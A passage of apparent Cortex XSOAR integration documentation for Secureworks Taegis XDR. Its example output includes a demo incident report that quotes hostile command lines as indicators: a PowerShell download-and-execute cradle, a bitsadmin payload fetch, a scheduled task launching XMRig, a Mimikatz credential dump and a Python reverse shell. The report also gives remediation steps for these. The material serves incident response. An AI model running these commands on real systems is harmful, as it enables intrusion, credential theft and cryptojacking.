hosts: pcmx0024, SCI\SRO-KI02, PCUS0201, PCDE0604, PCNLMBA-HR, and sro-ki04 to prevent further execution and lateral movement.<br/>  - Remove unauthorized binaries and artifacts:<br/>    - Delete \`C:\Users\takahashi.hiroki\xmrig.exe\` and any other copies of xmrig.exe under user profiles referenced.<br/>    - Delete \`C:\Users\tom.wall\Documents\mim\mimi\mimikatz.exe\` and the script \`C:\Users\tom.wall\Documents\mim\mimi.ps1\` if not approved.<br/>  - Remove persistence:<br/>    - Delete the scheduled task named “MSOFFICEER”.<br/>  - Block outbound communication to known artifacts:<br/>    - Block monerohash[.]com:2222 egress from the environment.<br/>    - Block egress to 20[.]42[.]96[.]49:80 and threatactor[.]io:443 at network controls.<br/>- Credential hygiene:<br/>  - Reset passwords and revoke sessions for accounts observed in the activity (SCI\francisco.esquivel, SCI\takahashi.hiroki, amanda.walters, tom.wall) and enforce new credentials.<br/>  - Invalidate any cached credentials/tokens on sro-ki04 due to Mimikatz execution; consider LSASS memory exposure.<br/>- PowerShell execution policy and script control:<br/>  - Enforce constrained language mode and restrict PowerShell script execution to signed scripts only across Windows endpoints (mitigates abuse of PowerShell for remote downloads and tool execution).<br/>- Hardening native tool abuse:<br/>  - Disable or restrict mshta.exe execution where not required (application control rules), reducing the ability to execute inline VBScript payloads.<br/>  - Remove or restrict legacy utilities such as bitsadmin where not required.<br/>- System integrity (macOS):<br/>  - On PCNLMBA-HR, remove any unauthorized Python scripts in temp paths and validate launch agents/daemons for persistence; ensure root-level shells are not being invoked by unauthorized processes.<br/><br/>Preventive mitigations (mapping to common guidance):<br/>- Implement application allowlisting to prevent execution of unauthorized binaries like xmrig.exe and credential access tools (e.g., prevent execution from user profile paths).<br/>- Enforce least-privilege for users; avoid running high-risk scripts with elevated privileges.<br/>- Configure network egress filtering to disallow direct outbound to mining pools and untrusted IPs/domains.<br/>- Apply script control policies to disallow mshta.exe and restrict WSH usage where not operationally required.<br/>- Ensure endpoint protection is configured to detect and block credential dumping behavior and LSASS access attempts.<br/><br/>Entity-specific actions:<br/>- pcmx0024: Remove xmrig.exe under SCI\francisco.esquivel’s profile; verify no residual scheduled tasks or startup items invoke mshta for mining.<br/>- SCI\SRO-KI02: Remove \`C:\Users\takahashi.hiroki\xmrig.exe\`; delete scheduled task “MSOFFICEER”.<br/>- PCUS0201: Investigate and remove any artifacts retrieved from hxxp://20[.]42[.]96[.]49:80/psrun2.txt; restrict PowerShell -EncodedCommand and -ExecutionPolicy bypass usage.<br/>- sro-ki04: Remove \`mimikatz.exe\` and the invoking script; perform credential resets and a focused compromise assessment for lateral movement artifacts.<br/>- PCNLMBA-HR: Remove the reverse shell Python script; audit launch agents and temporary directories; ensure root access usage is compliant.<br/>- PCDE0604: Validate business justification for C:\Bin\Discover.cmd; if unauthorized, remove or secure the script and review recent outputs/changes (e.g., service changes from sc).<br/><br/>---<br/><br/>## References<br/>- MITRE ATT&CK T1218.005: Mshta - Binaries, Proxy Execution. Abuse of mshta.exe to execute scripts and payloads.<br/>  https:<span>//</span>attack.mitre.org/techniques/T1218/005/<br/>- MITRE ATT&CK T1059.001: Command and Scripting Interpreter: PowerShell - Using PowerShell to download and execute remote code.<br/>  https:<span>//</span>attack.mitre.org/techniques/T1059/001/<br/>- MITRE ATT&CK T1053.005: Scheduled Task/Job: Scheduled Task - Creating scheduled tasks for persistence.<br/>  https:<span>//</span>attack.mitre.org/techniques/T1053/005/<br/>- MITRE ATT&CK T1003: OS Credential Dumping - Use of tools like Mimikatz to access credentials.<br/>  https:<span>//</span>attack.mitre.org/techniques/T1003/<br/>- MITRE ATT&CK T1059.006: Command and Scripting Interpreter: Python - Use of Python to execute shell/reverse shell code on macOS/Linux.<br/>  https:<span>//</span>attack.mitre.org/techniques/T1059/006/<br/>- MITRE ATT&CK T1082: System Information Discovery - Use of native commands to enumerate system info.<br/>  https:<span>//</span>attack.mitre.org/techniques/T1082/<br/>- MITRE ATT&CK T1049: System Network Connections Discovery - netstat and related commands to discover network connections.<br/>  https:<span>//</span>attack.mitre.org/techniques/T1049/ | ## Incident Summary:<br/>Between 2024-08-05 and 2026-02-05 (UTC), multiple hosts across the environment executed suspicious command lines indicative of unauthorized payload retrieval, persistence, credential access tooling, crypto-mining activity, and a reverse shell attempt. Affected assets include Windows hosts pcmx0024, SCI\SRO-KI02, PCUS0201, PCDE0604, sro-ki04 (sro-ki04.sci.local), and macOS host PCNLMBA-HR. Notable suspicious entities observed were command usage of mshta.exe to spawn XMRig with pool monerohash[.]com:2222, PowerShell downloading and invoking a remote script from 20[.]42[.]96[.]49, scheduled task “MSOFFICEER” configured to run mshta to launch XMRig daily, Mimikatz executions from C:\Users\tom.wall\Documents\mim\mimi\mimikatz.exe, a Python reverse shell attempt to localhost:9001, and discovery commands sourced from C:\Bin\Discover.cmd. The potential impact includes unauthorized resource consumption (mining), credential exposure, remote code execution, and post-compromise discovery. Based on the data, the root cause appears to be multiple unauthorized tool executions introduced via native utilities (bitsadmin, mshta, PowerShell) and local scripts.<br/><br/>---<br/><br/>## Incident Details<br/><br/>pcmx0024<br/>On this workstation, mshta.exe executed inline VBScript that created a WScript.Shell object to run a user-directory XMRig binary with parameters pointing to monerohash[.]com:2222 and a long wallet/user string. These executions occurred repeatedly at 19:00 UTC on different dates. The mshta command line directly references the intended XMRig binary under the user profile for SCI\francisco.esquivel, and the syntax indicates mshta was used to launch the miner and then close the window.<br/><br/>SCI\SRO-KI02<br/>On this host, cmd initiated bitsadmin to download a file named xmrig.exe from hxxp://threatactor[.]io:443/xmrig.exe into the user profile for SCI\takahashi.hiroki. Immediately after, cmd created a scheduled task named “MSOFFICEER” set for 19:00 daily that executes an mshta inline VBScript to CreateObject("Wscript.Shell") and run the same xmrig.exe with pool monerohash[.]com:2222 and arguments, then close the window. This sequence indicates payload retrieval followed by persistence to re-launch the miner at a fixed time.<br/><br/>PCUS0201<br/>PowerShell executed with ExecutionPolicy bypass and an encoded command that decodes to IEX ((New-Object Net.WebClient).DownloadString('hxxp://20[.]42[.]96[.]49:80/psrun2.txt')). Multiple process records show the same event with the same decoded command, indicating the host attempted to download and invoke a remote script from an IP address.<br/><br/>PCNLMBA-HR (macOS)<br/>A python3 process was executed (as root) via bash from Terminal, supplying a large inline Python script that attempts to connect back to localhost on port 9001, redirect standard file descriptors to the socket, spawn /bin/bash via pty, and handle timeouts. This is consistent with a reverse shell testing or attempt to establish an interactive shell.<br/><br/>PCDE0604<br/>A series of discovery-related commands were run in close succession, all spawned by cmd.exe executing C:\Bin\Discover.cmd. Commands included stopping the Windows Update service (sc stop wuauserv), systeminfo, netstat -anop tcp, hostname, and net config workstation. The parent command line shows these were orchestrated by a script at C:\Bin\Discover.cmd.<br/><br/>sro-ki04 / sro-ki04.sci.local<br/>Over multiple dates, PowerShell ran with -ExecutionPolicy unrestricted and a script at C:\Users\tom.wall\Documents\mim\mimi.ps1, which then executed mimikatz.exe with the command line "privilege::debug sekurlsa::logonpasswords exit". Evidence shows occurrences on 2026-01-28, 2026-01-30, 2026-02-01, 2026-02-03, and 2026-02-05 (UTC). Related alert records also tied activity to LSASS process context as part of the alert evidence. The mimikatz binary resided in the user’s Documents path.<br/><br/>### Timeline<br/>2024-08-05T13:34:59.476000Z PowerShell on PCUS0201 executed an encoded command that decodes to download and invoke a script from hxxp://20[.]42[.]96[.]49:80/psrun2.txt.<br/><br/>2024-08-05T13:34:59.476000Z PowerShell on PCUS0201 executed the same encoded download-and-execute command from hxxp://20[.]42[.]96[.]49:80/psrun2.txt. (duplicate record)<br/><br/>2024-08-05T13:34:59.476000Z PowerShell on PCUS0201 executed an encoded command consistent with a WebClient download from 20[.]42[.]96[.]49.<br/><br/>2024-08-05T13:34:59.476000Z PowerShell on PCUS0201 executed an encoded command consistent with a WebClient download from 20[.]42[.]96[.]49. (duplicate record)<br/><br/>2026-01-07T19:00:00.160848Z On pcmx0024, mshta.exe executed inline VBScript to CreateObject(Wscript.Shell) and run user xmrig.exe with pool monerohash[.]com:2222.<br/><br/>2026-01-09T14:02:31.783000Z On SCI\SRO-KI02, cmd launched bitsadmin to download xmrig.exe from hxxp://threatactor[.]io:443/xmrig.exe to C:\Users\takahashi.hiroki\xmrig.exe.<br/><br/>2026-01-09T14:03:18.025000Z On SCI\SRO-KI02, cmd created a scheduled task “MSOFFICEER” to run mshta vbscript that launches xmrig.exe pointing to monerohash[.]com:2222 daily at 19:00.<br/><br/>2026-01-09T19:00:00.264224Z On pcmx0024, mshta.exe again executed inline VBScript to run user xmrig.exe with the same mining parameters.<br/><br/>2026-01-19T10:51:55.855781Z On PCNLMBA-HR (macOS), python3 executed an inline script to establish a reverse bash shell via localhost:9001, with stdio redirection and pty.spawn('/bin/bash').<br/><br/>2026-01-20T03:00:01.369302Z On PCDE0604, sc.exe invoked to stop the Windows Update service (wuauserv) from C:\Bin\Discover.cmd.<br/><br/>2026-01-20T03:01:02.365639Z On PCDE0604, netstat -anop tcp executed from C:\Bin\Discover.cmd.<br/><br/>2026-01-20T03:01:02.701016Z On PCDE0604, hostname executed from C:\Bin\Discover.cmd.<br/><br/>2026-01-20T03:01:03.349585Z On PCDE0604, net config workstation executed from C:\Bin\Discover.cmd.<br/><br/>2026-01-28T12:33:57.585518Z On sro-ki04, mimikatz.exe executed via PowerShell script C:\Users\tom.wall\Documents\mim\mimi.ps1 with "privilege::debug sekurlsa::logonpasswords exit".<br/><br/>2026-01-28T19:00:00.314073Z On pcmx0024, mshta.exe executed inline VBScript to run user xmrig.exe with monerohash[.]com:2222.<br/><br/>2026-02-01T12:33:57.538271Z On sro-ki04.sci.local, mimikatz.exe executed via PowerShell with the same command line.<br/><br/>2026-02-01T19:00:00.513019Z On pcmx0024, mshta.exe executed inline VBScript to run user xmrig.exe with monerohash[.]com:2222.<br/><br/>2026-02-03T12:33:57.743120Z On sro-ki04, mimikatz.exe executed via PowerShell with the same command line.<br/><br/>2026-02-05T12:33:58.183690Z On sro-ki04, mimikatz.exe executed via PowerShell with the same command line.<br/><br/>### Technical Indicators<br/><br/>\| Type \| Value \| Observed On \| First Seen (UTC) \| Command Line / Notes \|<br/>\|---\|---\|---\|---\|---\|<br/>\| Host \| pcmx0024 \| mshta/XMRig runs \| 2026-01-07T19:00:00.160848Z \| \`C:\Windows\system32\mshta.EXE "vbscript:CreateObject(Wscript.Shell).(C:\Users\francisco.esquivel\xmrig.exe --donate-level 1 -o monerohash.com:2222 -u 84XFxjQ... -p x -k,0,true)(window.clos"\` \|<br/>\| Host \| SCI\SRO-KI02 \| bitsadmin download \| 2026-01-09T14:02:31.783000Z \| \`bitsadmin /transfer XMRig hxxp://threatactor[.]io:443/xmrig.exe "C:\Users\takahashi.hiroki\xmrig.exe"\` \|<br/>\| Task \| MSOFFICEER \| SCI\SRO-KI02 \| 2026-01-09T14:03:18.025000Z \| \`schtasks /create /sc daily /st 19:00 /tn "MSOFFICEER" /tr "mshta vbscript:CreateObject(\"Wscript.Shell\").(\"C:\Users\takahashi.hiroki\xmrig.exe --donate-level 1 -o monerohash.com:2222 -u 84XFxjQ... -p x -k\",0,true)(window.close)" /F\` \|<br/>\| Domain \| monerohash[.]com:2222 \| Used by XMRig \| 2026-01-07T19:00:00.160848Z \| Referenced in mshta/XMRig command lines \|<br/>\| URL \| hxxp://threatactor[.]io:443/xmrig.exe \| Payload source \| 2026-01-09T14:02:31.783000Z \| XMRig download via bitsadmin \|<br/>\| IP \| 20[.]42[.]96[.]49:80 \| Remote script \| 2024-08-05T13:34:59.476000Z \| \`powershell -ep bypass -enc ... IEX ((New-Object Net.WebClient).DownloadString('hxxp://20[.]42[.]96[.]49:80/psrun2.txt'))\` \|<br/>\| User \| SCI\francisco.esquivel \| pcmx0024 \| 2026-01-07T19:00:00.160848Z \| Executed mshta inline VBScript launching XMRig \|<br/>\| User \| SCI\takahashi.hiroki \| SCI\SRO-KI02 \| 2026-01-09T14:02:31.783000Z \| Initiated bitsadmin and scheduled task for XMRig \|<br/>\| User \| amanda.walters \| PCUS0201 \| 2024-08-05T13:34:59.476000Z \| PowerShell WebClient download and invoke \|<br/>\| User \| root (macOS) \| PCNLMBA-HR \| 2026-01-19T10:51:55.855781Z \| Python reverse shell attempt to localhost:9001 \|<br/>\| File \| C:\Users\tom.wall\Documents\mim\mimi\mimikatz.exe \| sro-ki04 \| 2026-01-28T12:33:57.585518Z \| \`"mimikatz.exe" privilege::debug sekurlsa::logonpasswords exit\` \|<br/>\| Script \| C:\Bin\Discover.cmd \| PCDE0604 \| 2026-01-20T03:00:01.369302Z \| Parent of sc/systeminfo/netstat/hostname/net commands \|<br/><br/>Commands (<=300 chars):<br/>- \`C:\Windows\system32\mshta.EXE "vbscript:CreateObject(Wscript.Shell).(C:\Users\francisco.esquivel\xmrig.exe --donate-level 1 -o monerohash.com:2222 -u 84XFxjQVYo... -p x -k,0,true)(window.clos"\`<br/>- \`bitsadmin /transfer XMRig hxxp://threatactor[.]io:443/xmrig.exe "C:\Users\takahashi.hiroki\xmrig.exe"\`<br/>- \`schtasks /create /sc daily /st 19:00 /tn "MSOFFICEER" /tr "mshta vbscript:CreateObject(\"Wscript.Shell\").(\"C:\Users\takahashi.hiroki\xmrig.exe --donate-level 1 -o monerohash.com:2222 -u 84XFxjQ... -p x -k\",0,true)(window.close)" /F\`<br/>- \`"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -ep bypass -enc IEX ((New-Object Net.WebClient).DownloadString('hxxp://20[.]42[.]96[.]49:80/psrun2.txt'))\`<br/>- \`python3 -c import socket,os,pty,sys,signal; sock=socket.socket(); sock.connect(('localhost',9001)); [os.dup2(sock.fileno(),i) for i in range(3)]; pty.spawn('/bin/bash')\` (truncated)<br/><br/>### Process Tree<br/><br/>- PCUS0201<br/>\`\`\`<br/>C:\Windows\Explorer.EXE<br/>└─ "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -ep bypass -enc IEX ((New-Object Net.WebClient).DownloadString('hxxp://20[.]42[.]96[.]49:80/psrun2.txt'))<br/>\`\`\`<br/><br/>- SCI\SRO-KI02<br/>\`\`\`<br/>cmd.exe /c bitsadmin /transfer XMRig hxxp://threatactor[.]io:443/xmrig.exe "C:\Users\takahashi.hiroki\xmrig.exe"<br/>cmd.exe /c schtasks /create /sc daily /st 19:00 /tn "MSOFFICEER" /tr "mshta vbscript:CreateObject(\"Wscript.Shell\").(\"C:\Users\takahashi.hiroki\xmrig.exe --donate-level 1 -o monerohash.com:2222 -u 84XFxjQ... -p x -k\",0,true)(window.close)" /F<br/>\`\`\`<br/><br/>- pcmx0024<br/>\`\`\`<br/>svchost.exe<br/>└─ C:\Windows\system32\mshta.EXE "vbscript:CreateObject(Wscript.Shell).(C:\Users\francisco.esquivel\xmrig.exe --donate-level 1 -o monerohash.com:2222 -u 84XFxjQ... -p x -k,0,true)(window.clos"<br/>\`\`\`<br/><br/>- sro-ki04 / sro-ki04.sci.local<br/>\`\`\`<br/>"powershell.EXE" -ExecutionPolicy unrestricted -File C:\Users\tom.wall\Documents\mim\mimi.ps1<br/>└─ "mimikatz.exe" privilege::debug sekurlsa::logonpasswords exit<br/>\`\`\`<br/><br/>- PCNLMBA-HR (macOS)<br/>\`\`\`<br/>/System/Applications/Utilities/Terminal.app/Contents/MacOS/Terminal<br/>└─ /bin/bash<br/>   └─ python3 -c [reverse shell to localhost:9001 ...]  (large inline script)<br/>\`\`\`<br/><br/>---<br/><br/>## Remediations and Mitigations<br/>- Confirm with appropriate stakeholders whether any of this activity (e.g., use of XMRig, Mimikatz tests, reverse shell testing, discovery script C:\Bin\Discover.cmd) was authorized.<br/><br/>If confirmed as a security incident, take the following actions:<br/>- Containment and eradication:<br/>  - Isolate affected hosts: pcmx0024, SCI\SRO-KI02, PCUS0201, PCDE0604, PCNLMBA-HR, and sro-ki04 to prevent further execution and lateral movement.<br/>  - Remove unauthorized binaries and artifacts:<br/>    - Delete \`C:\Users\takahashi.hiroki\xmrig.exe\` and any other copies of xmrig.exe under user profiles referenced.<br/>    - Delete \`C:\Users\tom.wall\Documents\mim\mimi\mimikatz.exe\` and the script \`C:\Users\tom.wall\Documents\mim\mimi.ps1\` if not approved.<br/>  - Remove persistence:<br/>    - Delete the scheduled task named “MSOFFICEER”.<br/>  - Block outbound communication to known artifacts:<br/>    - Block monerohash[.]com:2222 egress from the environment.<br/>    - Block egress to 20[.]42[.]96[.]49:80 and threatactor[.]io:443 at network controls.<br/>- Credential hygiene:<br/>  - Reset passwords and revoke sessions for accounts observed in the activity (SCI\francisco.esquivel, SCI\takahashi.hiroki, amanda.walters, tom.wall) and enforce new credentials.<br/>  - Invalidate any cached credentials/tokens on sro-ki04 due to Mimikatz execution; consider LSASS memory exposure.<br/>- PowerShell execution policy and script control:<br/>  - Enforce constrained language mode and restrict PowerShell script execution to signed scripts only across Windows endpoints (mitigates abuse of PowerShell for remote downloads and tool execution).<br/>- Hardening native tool abuse:<br/>  - Disable or restrict mshta.exe execution where not required (application control rules), reducing the ability to execute inline VBScript payloads.<br/>  - Remove or restrict legacy utilities such as bitsadmin where not required.<br/>- System integrity (macOS):<br/>  - On PCNLMBA-HR, remove any unauthorized Python scripts in temp paths and validate launch agents/daemons for persistence; ensure root-level shells are not being invoked by unauthorized processes.<br/><br/>Preventive mitigations (mapping to common guidance):<br/>- Implement application allowlisting to prevent execution of unauthorized binaries like xmrig.exe and credential access tools (e.g., prevent execution from user profile paths).<br/>- Enforce least-privilege for users; avoid running high-risk scripts with elevated privileges.<br/>- Configure network egress filtering to disallow direct outbound to mining pools and untrusted IPs/domains.<br/>- Apply script control policies to disallow mshta.exe and restrict WSH usage where not operationally required.<br/>- Ensure endpoint protection is configured to detect and block credential dumping behavior and LSASS access attempts.<br/><br/>Entity-specific actions:<br/>- pcmx0024: Remove xmrig.exe under SCI\francisco.esquivel’s profile; verify no residual scheduled tasks or startup items invoke mshta for mining.<br/>- SCI\SRO-KI02: Remove \`C:\Users\takahashi.hiroki\xmrig.exe\`; delete scheduled task “MSOFFICEER”.<br/>- PCUS0201: Investigate and remove any artifacts retrieved from hxxp://20[.]42[.]96[.]49:80/psrun2.txt; restrict PowerShell -EncodedCommand and -ExecutionPolicy bypass usage.<br/>- sro-ki04: Remove \`mimikatz.exe\` and the invoking script; perform credential resets and a focused compromise assessment for lateral movement artifacts.<br/>- PCNLMBA-HR: Remove the reverse shell Python script; audit launch agents and temporary directories; ensure root access usage is compliant.<br/>- PCDE0604: Validate business justification for C:\Bin\Discover.cmd; if unauthorized, remove or secure the script and review recent outputs/changes (e.g., service changes from sc).<br/><br/>---<br/><br/>## References<br/>- MITRE ATT&CK T1218.005: Mshta - Binaries, Proxy Execution. Abuse of mshta.exe to execute scripts and payloads.<br/>  https:<span>//</span>attack.mitre.org/techniques/T1218/005/<br/>- MITRE ATT&CK T1059.001: Command and Scripting Interpreter: PowerShell - Using PowerShell to download and execute remote code.<br/>  https:<span>//</span>attack.mitre.org/techniques/T1059/001/<br/>- MITRE ATT&CK T1053.005: Scheduled Task/Job: Scheduled Task - Creating scheduled tasks for persistence.<br/>  https:<span>//</span>attack.mitre.org/techniques/T1053/005/<br/>- MITRE ATT&CK T1003: OS Credential Dumping - Use of tools like Mimikatz to access credentials.<br/>  https:<span>//</span>attack.mitre.org/techniques/T1003/<br/>- MITRE ATT&CK T1059.006: Command and Scripting Interpreter: Python - Use of Python to execute shell/reverse shell code on macOS/Linux.<br/>  https:<span>//</span>attack.mitre.org/techniques/T1059/006/<br/>- MITRE ATT&CK T1082: System Information Discovery - Use of native commands to enumerate system info.<br/>  https:<span>//</span>attack.mitre.org/techniques/T1082/<br/>- MITRE ATT&CK T1049: System Network Connections Discovery - netstat and related commands to discover network connections.<br/>  https:<span>//</span>attack.mitre.org/techniques/T1049/ | 2 | assets: SUCCESS<br/>events: SUCCESS<br/>alerts: SUCCESS<br/>__typename: InvestigationProcessingStatus | 9.6 | 133 | Cortex XSOAR | INV01383 | ACTIVE | id: 96072<br/>name: [TCU] Smiths Cogwheels Inc.<br/>subscriptions: {"granted": [{"serviceName": "Network Detection and Response", "__typename": "TenantSubscription"}, {"serviceName": "Access Point", "__typename": "TenantSubscription"}, {"serviceName": "PROVISIONING - MDR", "__typename": "TenantSubscription"}, {"serviceName": "Taegis Native Agent", "__typename": "TenantSubscription"}, {"serviceName": "PROVISIONING - MXDR Plus", "__typename": "TenantSubscription"}, {"serviceName": "XDR Demo", "__typename": "TenantSubscription"}, {"serviceName": "MXDR OT", "__typename": "TenantSubscription"}, {"serviceName": "Identity Detection and Response", "__typename": "TenantSubscription"}, {"serviceName": "Unlimited Response", "__typename": "TenantSubscription"}], "__typename": "TenantSubscriptions"}<br/>__typename: TenantV4 | 96072 | 96072 | 2026-04-13 - [Demo] Multi-vendor endpoint detections | SECURITY_INVESTIGATION | 2026-12-15T23:50:34.066321Z | EXAMPLE0CLIENT0ID0000000000000000@clients | id: EXAMPLE0CLIENT0ID0000000000000000@clients<br/>name: POV_STUDIO<br/>displayName: POV_STUDIO<br/>identity: {"id": "WcmjPzfYoXFe9Ms8Bs9F1RGYlJzlnYIP", "name": "POV_STUDIO", "clientID": "WcmjPzfYoXFe9Ms8Bs9F1RGYlJzlnYIP", "tenantID": "96072", "environment": "production", "__typename": "Client"}<br/>__typename: Subject | [https:<span>//</span>ctpx.secureworks.com/investigations/c4d2df05-6707-46e9-b45d-3b7118992097](https:<span>//</span>ctpx.secureworks.com/investigations/c4d2df05-6707-46e9-b45d-3b7118992097) |

### taegis-fetch-comments

***
Fetch comments by Investigation ID.

#### Base Command

`taegis-fetch-comments`

#### Input

| **Argument Name** | **Description** | **Required** |
| --- | --- | --- |
| id | Investigation ID. | Required |
| tenant_id | Tenant ID. | Optional |

#### Context Output

| **Path** | **Type** | **Description** |
| --- | --- | --- |
| TaegisXDR.Comments.id | String | The comment ID. |
| TaegisXDR.Comments.authorId | String | The ID of the comment author. |
| TaegisXDR.Comments.author.given_name | String | The author given name. |
| TaegisXDR.Comments.author.family_name | String | The author family name. |
| TaegisXDR.Comments.author.email_normalized | String | The author normalized email. |
| TaegisXDR.Comments.comment | String | The comment text. |
| TaegisXDR.Comments.createdAt | Date | The time the comment was created. |
| TaegisXDR.Comments.updatedAt | Date | The time the comment was last updated. |

#### Command example

```!taegis-fetch-comments id="c4d2df05-6707-46e9-b45d-3b7118992097"```

#### Context Example

```json
{
    "TaegisXDR": {
        "Comments": [
            {
                "author": null,
                "authorId": "EXAMPLE0CLIENT0ID0000000000000000@clients",
                "comment": "Comment updated from Cortex XSOAR",
                "createdAt": "2026-12-15T23:20:34.2734Z",
                "id": "915e2b3f-6ab0-4e22-a8f4-1c4c67639837",
                "updatedAt": "2026-12-15T23:47:47.704172Z"
            },
            {
                "author": {
                    "email_normalized": "Sophos",
                    "family_name": "Sophos",
                    "given_name": "Sophos",
                    "id": "5405"
                },
                "authorId": "5405",
                "comment": "Containment and eradication: Isolate affected hosts: pcmx0024, SCI\\SRO-KI02, PCUS0201, PCDE0604, PCNLMBA-HR, and sro-ki04 to prevent further execution and lateral movement.",
                "createdAt": "2026-12-15T23:16:58.792317Z",
                "id": "a9a1bbfa-784b-4f08-996e-41f67a77c950",
                "updatedAt": "2026-12-15T23:16:58.792317Z"
            }
        ]
    }
}
```

#### Human Readable Output

>### Taegis XDR Case Comments
>
>**Unknown** - 2026-12-15T23:20:34.2734Z
>
>Comment updated from Cortex XSOAR
>
>---
>
>**Sophos Sophos** - 2026-12-15T23:16:58.792317Z
>
>Containment and eradication: Isolate affected hosts: pcmx0024, SCI\SRO-KI02, PCUS0201, PCDE0604, PCNLMBA-HR, and sro-ki04 to prevent further execution and lateral movement.
>
>---

### taegis-create-comment

***
Create a comment on an investigation.

#### Base Command

`taegis-create-comment`

#### Input

| **Argument Name** | **Description** | **Required** |
| --- | --- | --- |
| id | Investigation ID. | Required |
| comment | Comment text. | Required |
| tenant_id | Tenant ID. | Optional |

#### Context Output

There is no context output for this command.

#### Command example

```!taegis-create-comment id="375d0b2a-f805-43d6-b29c-98d7439e20a3" comment="Comment created from Cortex XSOAR"```

#### Context Example

```json
{
    "TaegisXDR": {
        "CommentCreate": {
            "id": "c69c213d-46fa-4a09-9b42-dbf26e9d4586"
        }
    }
}
```

#### Human Readable Output

>### Taegis Comment
>
>|id|
>|---|
>| c69c213d-46fa-4a09-9b42-dbf26e9d4586 |

### taegis-update-comment

***
Update an existing comment.

#### Base Command

`taegis-update-comment`

#### Input

| **Argument Name** | **Description** | **Required** |
| --- | --- | --- |
| id | Comment ID. | Required |
| comment | New comment text. | Required |

#### Context Output

There is no context output for this command.

#### Command example

```!taegis-update-comment id="915e2b3f-6ab0-4e22-a8f4-1c4c67639837" comment="Comment updated from Cortex XSOAR"```

#### Context Example

```json
{
    "TaegisXDR": {
        "CommentUpdate": {
            "id": "915e2b3f-6ab0-4e22-a8f4-1c4c67639837"
        }
    }
}
```

#### Human Readable Output

>### Taegis Comment
>
>|id|
>|---|
>| 915e2b3f-6ab0-4e22-a8f4-1c4c67639837 |

### taegis-fetch-comment

***
Fetch a specific comment by ID.

#### Base Command

`taegis-fetch-comment`

#### Input

| **Argument Name** | **Description** | **Required** |
| --- | --- | --- |
| id | Comment ID. | Required |

#### Context Output

There is no context output for this command.

#### Command example

```!taegis-fetch-comment id="915e2b3f-6ab0-4e22-a8f4-1c4c67639837"```

#### Context Example

```json
{
    "TaegisXDR": {
        "Comment": {
            "author_user": null,
            "comment": "Comment updated from Cortex XSOAR",
            "created_at": "2026-12-15T23:20:34.273973Z",
            "deleted_at": null,
            "id": "915e2b3f-6ab0-4e22-a8f4-1c4c67639837",
            "modified_at": null,
            "parent_id": "c4d2df05-6707-46e9-b45d-3b7118992097",
            "parent_type": "investigation"
        }
    }
}
```

#### Human Readable Output

>### Taegis Comment
>
>|comment|created_at|id|parent_id|parent_type|
>|---|---|---|---|---|
>| Comment updated from Cortex XSOAR | 2026-12-15T23:20:34.273973Z | 915e2b3f-6ab0-4e22-a8f4-1c4c67639837 | c4d2df05-6707-46e9-b45d-3b7118992097 | investigation |

### taegis-add-evidence-to-investigation

***
Add evidence (alerts, events, or a CQL alert query) to an investigation. At least one of alerts, events, or alert_query is required.

#### Base Command

`taegis-add-evidence-to-investigation`

#### Input

| **Argument Name** | **Description** | **Required** |
| --- | --- | --- |
| id | Investigation ID. | Required |
| alerts | Comma-separated alert IDs to add as evidence. | Optional |
| events | Comma-separated event IDs to add as evidence. | Optional |
| alert_query | CQL query selecting alerts to add as evidence. | Optional |

#### Context Output

There is no context output for this command.

#### Command example

```!taegis-add-evidence-to-investigation id="375d0b2a-f805-43d6-b29c-98d7439e20a3" alerts="alert://priv:event-filter:96072:1769776741055:8423be6b-a70d-5a9f-a8ae-f9477c3eaea8"```

#### Context Example

```json
{
    "TaegisXDR": {
        "InvestigationEvidenceUpdate": {
            "investigationId": "375d0b2a-f805-43d6-b29c-98d7439e20a3",
            "url": "https://ctpx.secureworks.com/investigations/375d0b2a-f805-43d6-b29c-98d7439e20a3"
        }
    }
}
```

#### Human Readable Output

>### Taegis Investigation Evidence
>
>|investigationId|url|
>|---|---|
>| 375d0b2a-f805-43d6-b29c-98d7439e20a3 | [https:<span>//</span>ctpx.secureworks.com/investigations/375d0b2a-f805-43d6-b29c-98d7439e20a3](https:<span>//</span>ctpx.secureworks.com/investigations/375d0b2a-f805-43d6-b29c-98d7439e20a3) |

### taegis-create-investigation

***
Create a new investigation.

#### Base Command

`taegis-create-investigation`

#### Input

| **Argument Name** | **Description** | **Required** |
| --- | --- | --- |
| title | Investigation title. | Required |
| priority | Investigation priority (1-4). | Optional |
| status | Investigation status. Possible values are: OPEN, ACTIVE, AWAITING_ACTION, SUSPENDED, CLOSED_AUTHORIZED_ACTIVITY, CLOSED_CONFIRMED_SECURITY_INCIDENT, CLOSED_FALSE_POSITIVE_ALERT, CLOSED_INCONCLUSIVE, CLOSED_INFORMATIONAL, CLOSED_NOT_VULNERABLE, CLOSED_THREAT_MITIGATED. | Optional |
| alerts | Comma-separated alert IDs to associate with the new investigation. | Optional |
| key_findings | Key findings. | Optional |
| type | Investigation type. Possible values are: SECURITY_INVESTIGATION, INCIDENT_RESPONSE, THREAT_HUNT, MANAGED_XDR_THREAT_HUNT, CTU_THREAT_HUNT, MANAGED_XDR_ELITE_THREAT_HUNT, SECUREWORKS_INCIDENT_RESPONSE. | Optional |
| assignee_id | Assignee to set on the new investigation. Use @customer, @secureworks, auth0\|..., or a tenant user UUID. | Optional |
| tags | Comma-separated tags. | Optional |

#### Context Output

There is no context output for this command.

#### Command example

```!taegis-create-investigation title="XSOAR docs generation test" priority=4 status=OPEN type=SECURITY_INVESTIGATION key_findings="Created by demisto-sdk generate-docs" assignee_id="@customer"```

#### Context Example

```json
{
    "TaegisXDR": {
        "Investigation": {
            "id": "6ece8a44-fd79-4c8d-99d7-549251618e79",
            "shortId": "INV01463",
            "url": "https://ctpx.secureworks.com/investigations/6ece8a44-fd79-4c8d-99d7-549251618e79"
        }
    }
}
```

#### Human Readable Output

>### Taegis Investigation
>
>|id|shortId|url|
>|---|---|---|
>| 6ece8a44-fd79-4c8d-99d7-549251618e79 | INV01463 | [https:<span>//</span>ctpx.secureworks.com/investigations/6ece8a44-fd79-4c8d-99d7-549251618e79](https:<span>//</span>ctpx.secureworks.com/investigations/6ece8a44-fd79-4c8d-99d7-549251618e79) |

### taegis-create-sharelink

***
Create a ShareLink to an investigation, alert, or other Taegis object.

#### Base Command

`taegis-create-sharelink`

#### Input

| **Argument Name** | **Description** | **Required** |
| --- | --- | --- |
| id | ID of the investigation, alert, or other object to create a ShareLink for. | Required |
